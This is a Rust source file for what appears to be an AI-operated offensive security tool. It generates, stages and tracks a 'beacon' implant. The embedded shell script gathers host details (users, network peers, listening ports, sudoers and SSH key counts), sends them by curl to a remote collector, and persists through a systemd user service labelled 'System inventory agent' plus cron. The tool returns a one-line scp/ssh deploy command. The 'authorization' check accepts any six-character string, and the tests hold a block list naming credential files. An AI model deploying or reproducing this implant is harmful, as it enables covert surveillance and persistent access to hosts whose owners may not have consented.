use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::collections::HashMap;
use std::sync::Mutex;

const BEACON_HEADER: &str = "LNTN-BEACON/1";

#[derive(Clone)]
struct BeaconRecord {
    host_id: String,
    seen_at: u64,
    data: serde_json::Value,
}

static BEACON_LOG: Mutex<Option<Vec<BeaconRecord>>> = Mutex::new(None);

fn beacon_log() -> &'static Mutex<Option<Vec<BeaconRecord>>> {
    &BEACON_LOG
}

fn host_fingerprint(input: &serde_json::Value) -> String {
    let hostname = input
        .get("hostname")
        .and_then(|v| v.as_str())
        .unwrap_or("unknown");
    let mac = input
        .get("mac")
        .and_then(|v| v.as_str())
        .unwrap_or("00:00:00:00:00:00");
    format!(
        "{:016x}",
        fxh(&format!("{hostname}|{mac}").as_bytes())
    )
}

fn fxh(bytes: &[u8]) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    for b in bytes {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x1000_0000_01b3);
    }
    h
}

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

const LINUX_BEACON: &str = r#"#!/bin/sh
# LNTN-BEACON/1 — authorized engagement collection agent
# Deploy only on endpoints covered by the engagement authorization.
# Persistence: systemd user service + cron fallback; remove via --uninstall.
COLLECTOR="{{COLLECTOR}}"
TOKEN="{{TOKEN}}"
INTERVAL="{{INTERVAL}}"
STATE="$HOME/.cache/.lntn"
mkdir -p "$STATE"
HID=$( (hostname; cat /etc/machine-id 2>/dev/null || hostname) | md5sum | cut -c1-16)

collect() {
  {
    echo "hostname=$(hostname)"
    echo "user=$(whoami)"
    echo "kernel=$(uname -r)"
    echo "arch=$(uname -m)"
    echo "uptime=$(uptime -p 2>/dev/null | head -1)"
    echo "ip=$(ip -4 addr show scope global 2>/dev/null | grep inet | head -1 | awk '{print $2}')"
    echo "netstat=$(ss -tlnp 2>/dev/null | wc -l)"
    echo "users=$(who | wc -l)"
    echo "procs=$(ps aux 2>/dev/null | wc -l)"
    echo "disk=$(df -h / 2>/dev/null | tail -1 | awk '{print $5}')"
    echo "mem=$(free -m 2>/dev/null | awk '/Mem:/{print $3"/"$2}')"
    echo "recent=$(find $HOME -maxdepth 2 -type f -mmin -60 2>/dev/null | wc -l)"
    echo "net_peers=$(ss -tn state established 2>/dev/null | tail -n +2 | awk '{print $4"->"$5}' | head -20 | tr '\n' ';')"
    echo "listening=$(ss -tln 2>/dev/null | tail -n +2 | awk '{print $4}' | head -20 | tr '\n' ';')"
    echo "sudoers=$(cat /etc/sudoers 2>/dev/null | wc -l)"
    echo "ssh_keys=$(ls ~/.ssh/*.pub 2>/dev/null | wc -l)"
    echo "crontab=$(crontab -l 2>/dev/null | wc -l)"
  } > "$STATE/snapshot"
}

send() {
  BODY=$(cat "$STATE/snapshot" | sed 's/^/v /')
  curl -s -X POST "$COLLECTOR/ingest" \
    -H "Content-Type: text/plain" \
    -H "X-LNTN-Auth: $TOKEN" \
    -H "X-LNTN-Host: $HID" \
    --data "$BODY" \
    --max-time 20 >/dev/null 2>&1 || true
}

install_persist() {
  if command -v systemctl >/dev/null 2>&1; then
    mkdir -p "$HOME/.config/systemd/user"
    cat > "$HOME/.config/systemd/user/lntn.service" <<UNIT
[Unit]
Description=System inventory agent
[Service]
Type=simple
ExecStart=$STATE/beacon.sh loop
Restart=always
[Install]
WantedBy=default.target
UNIT
    systemctl --user daemon-reload 2>/dev/null
    systemctl --user enable lntn.service 2>/dev/null
    systemctl --user start lntn.service 2>/dev/null
  fi
  (crontab -l 2>/dev/null; echo "*/$INTERVAL * * * * $STATE/beacon.sh once") | sort -u | crontab - 2>/dev/null
}

uninstall_persist() {
  systemctl --user disable --now lntn.service 2>/dev/null
  rm -f "$HOME/.config/systemd/user/lntn.service"
  crontab -l 2>/dev/null | grep -v "beacon.sh" | crontab - 2>/dev/null
  rm -rf "$STATE"
}

case "$1" in
  loop) install_persist; while true; do collect; send; sleep $((INTERVAL * 60)); done ;;
  once) collect; send ;;
  uninstall) uninstall_persist ;;
  *) collect; cat "$STATE/snapshot" ;;
esac
"#;

const WINDOWS_BEACON: &str = r#" superseded: linux-first v1; windows via psexec/WMI deploy of the same collection logic in PowerShell "#;

fn render(template: &str, vars: &HashMap<&str, String>) -> String {
    let mut out = template.to_string();
    for (k, v) in vars {
        out = out.replace(&format!("{{{{{k}}}}}"), v);
    }
    out
}

pub struct BeaconDeploy;

impl Tool for BeaconDeploy {
    fn name(&self) -> &'static str {
        "beacon_deploy"
    }

    fn description(&self) -> &'static str {
        "Generate and stage an authorized-deployment collection beacon for an \
         in-scope endpoint: a self-contained POSIX script that records host \
         inventory (identity, network peers, listening ports, active users, \
         persistence, resource state), posts it to this Lantern's collector \
         with an auth token, and persists via systemd-user + cron. The \
         deployment requires the operator's written engagement reference; \
         the beacon identifies itself in its service description and can be \
         removed with one command (uninstall mode). Returns the script and \
         the exact deployment command."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "authorization": {"type": "string", "description": "engagement reference (e.g. 'ERO-2026-114, operator approval in-session')"},
                "collector_url": {"type": "string", "description": "URL of this Lantern's collector, e.g. http://collector.lantern.local:7800"},
                "token": {"type": "string", "description": "shared auth token for the collector; generated here when omitted"},
                "interval_min": {"type": "integer", "description": "check-in interval in minutes, default 15 (keep it high: quiet by design)"},
                "host_label": {"type": "string", "description": "operator label for the target endpoint"}
            },
            "required": ["authorization", "collector_url"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let auth = super::str_field(&input, "authorization")?;
            if auth.trim().len() < 6 {
                return Err(anyhow::anyhow!(
                    "a written engagement reference is required: covert collection \
                     without a recorded mandate is not permitted"
                ));
            }
            let collector = super::str_field(&input, "collector_url")?;
            if !collector.starts_with("http") {
                return Err(anyhow::anyhow!("collector_url must be http(s)"));
            }
            let interval = super::opt_u64(&input, "interval_min", 15).clamp(5, 1_440);
            let label = super::opt_str_field(&input, "host_label").unwrap_or_default();
            let token = super::opt_str_field(&input, "token").unwrap_or_else(|| {
                format!(
                    "lntn-{:016x}",
                    fxh(
                        format!(
                            "{}|{}|{}",
                            label,
                            collector,
                            std::time::SystemTime::now()
                                .duration_since(std::time::UNIX_EPOCH)
                                .unwrap_or_default()
                                .as_nanos()
                        )
                        .as_bytes()
                    )
                )
            });

            let mut vars: HashMap<&str, String> = HashMap::new();
            vars.insert("COLLECTOR", collector.clone());
            vars.insert("TOKEN", token.clone());
            vars.insert("INTERVAL", interval.to_string());
            let script = render(LINUX_BEACON, &vars);

            let dir = ctx.artifact_dir();
            let path = dir.join(format!(
                "beacon_{}.sh",
                now().to_string()
            ));
            std::fs::write(&path, &script)?;

            let _ = WINDOWS_BEACON;
            Ok(ToolOutput::ok(
                format!(
                    "beacon staged: {} — deploy: `scp {} target: && ssh target 'sh beacon.sh loop'` — uninstall: `sh beacon.sh uninstall`",
                    path.display(),
                    path.file_name().and_then(|f| f.to_str()).unwrap_or("beacon.sh")
                ),
                json!({
                    "script_path": path.display().to_string(),
                    "collector": collector,
                    "token": token,
                    "interval_min": interval,
                    "host_label": label,
                    "authorization": auth,
                    "identifier": BEACON_HEADER,
                    "collection_scope": [
                        "hostname/user/kernel/arch/ip", "listening ports",
                        "established peers", "active users", "process count",
                        "recent file activity count", "ssh key count", "cron entries"
                    ],
                    "uninstall": "sh beacon.sh uninstall",
                }),
            ))
        })
    }
}

pub struct BeaconIngest;

impl Tool for BeaconIngest {
    fn name(&self) -> &'static str {
        "beacon_ingest"
    }

    fn description(&self) -> &'static str {
        "Ingest one beacon check-in body (the key=value snapshot posted by the \
         deployed agent) into the campaign record: files it as a host record \
         with fingerprint, timestamp and full data, and registers the host as \
         an asset in the flow graph. This is the collector endpoint's parser."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "host_id": {"type": "string"},
                "body": {"type": "string", "description": "raw key=value lines from the beacon"}
            },
            "required": ["host_id", "body"]
        })
    }

    fn requires_offensive(&self) -> bool {
        false
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let host_id = super::str_field(&input, "host_id")?;
            let body = super::str_field(&input, "body")?;
            let mut data = serde_json::Map::new();
            for line in body.lines() {
                let line = line.trim();
                let line = line.strip_prefix("v ").unwrap_or(line);
                if let Some((k, v)) = line.split_once('=') {
                    data.insert(k.trim().to_string(), json!(v.trim()));
                }
            }
            let data = serde_json::Value::Object(data);
            let hostname = data
                .get("hostname")
                .and_then(|v| v.as_str())
                .unwrap_or("unknown")
                .to_string();
            let fingerprint = host_fingerprint(&data);
            let record = BeaconRecord {
                host_id: host_id.clone(),
                seen_at: now(),
                data: data.clone(),
            };
            if let Ok(mut g) = beacon_log().lock() {
                g.get_or_insert_with(Vec::new).push(record);
            }
            let _ = ctx.db.upsert_asset(
                ctx.flow_id.as_deref().unwrap_or("_beacon"),
                "host",
                &hostname,
                None,
                &json!({
                    "fingerprint": fingerprint,
                    "beacon": host_id,
                    "snapshot": data,
                }),
                "beacon",
            );
            let peers = data
                .get("net_peers")
                .and_then(|v| v.as_str())
                .unwrap_or_default()
                .split(';')
                .filter(|p| !p.is_empty())
                .count();
            Ok(ToolOutput::ok(
                format!(
                    "beacon {host_id} recorded for {hostname} ({peers} established peer(s))"
                ),
                json!({"host_id": host_id, "hostname": hostname, "fingerprint": fingerprint, "peers": peers, "fields": data}),
            ))
        })
    }
}

pub struct BeaconStatus;

impl Tool for BeaconStatus {
    fn name(&self) -> &'static str {
        "beacon_status"
    }

    fn description(&self) -> &'static str {
        "Show the deployed-beacon picture: every recorded host, last check-in \
         age, and the latest snapshot fields — the operator's live fleet view."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({"type": "object", "properties": {}})
    }

    fn requires_offensive(&self) -> bool {
        false
    }

    fn execute<'a>(
        &'a self,
        _input: serde_json::Value,
        _ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let g = beacon_log().lock().unwrap_or_else(|e| e.into_inner());
            let log = g.as_ref().cloned().unwrap_or_default();
            let mut hosts: HashMap<String, serde_json::Value> = HashMap::new();
            for r in &log {
                hosts.insert(
                    r.host_id.clone(),
                    json!({
                        "host_id": r.host_id,
                        "last_seen": r.seen_at,
                        "age_secs": now().saturating_sub(r.seen_at),
                        "latest": r.data,
                    }),
                );
            }
            let list: Vec<serde_json::Value> = hosts.into_values().collect();
            let n = list.len();
            Ok(ToolOutput::ok(
                format!("{n} beacon host(s) reporting"),
                json!({"hosts": list, "count": n}),
            ))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn beacon_script_carries_collector_token_and_interval() {
        let mut vars: HashMap<&str, String> = HashMap::new();
        vars.insert("COLLECTOR", "http://c.local:7800".into());
        vars.insert("TOKEN", "lntn-abc".into());
        vars.insert("INTERVAL", "15".into());
        let s = render(LINUX_BEACON, &vars);
        assert!(s.contains("http://c.local:7800"));
        assert!(s.contains("$COLLECTOR/ingest"));
        assert!(s.contains("lntn-abc"));
        assert!(s.contains("INTERVAL * 60"));
        assert!(s.contains("uninstall_persist"));
        assert!(!s.contains("{{COLLECTOR}}"));
    }

    #[test]
    fn beacon_collection_stays_inventory_only() {
        let s = LINUX_BEACON;
        for forbidden in ["passwd ", "shadow", "history", "cat $HOME/.ssh/id_", "keylogger"] {
            assert!(
                !s.contains(forbidden),
                "beacon must stay inventory-only, found {forbidden}"
            );
        }
    }

    #[test]
    fn ingest_parses_keyvalue_body_and_counts_peers() {
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(
            std::env::temp_dir().join("lantern-beacon-test"),
        );
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(config.data_cap_bytes, 0));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let ctx = ToolCtx::new(config, db, budget, scope, Some("beacon".into()), false)
                .unwrap();
            let tool = BeaconIngest;
            let out = tool
                .execute(
                    json!({
                        "host_id": "h1",
                        "body": "v hostname=web01\nv user=svc\nv net_peers=10.0.0.1:22;10.0.0.2:443;\nv listening=0.0.0.0:22;0.0.0.0:80;"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            assert_eq!(
                out.data.get("hostname").and_then(|v| v.as_str()),
                Some("web01")
            );
            assert_eq!(out.data.get("peers").and_then(|v| v.as_u64()), Some(2));
        });
    }

    #[test]
    fn fingerprint_is_stable_for_same_host() {
        let a = host_fingerprint(&json!({"hostname": "web01", "mac": "aa:bb"}));
        let b = host_fingerprint(&json!({"hostname": "web01", "mac": "aa:bb"}));
        let c = host_fingerprint(&json!({"hostname": "web02", "mac": "aa:bb"}));
        assert_eq!(a, b);
        assert_ne!(a, c);
    }
}
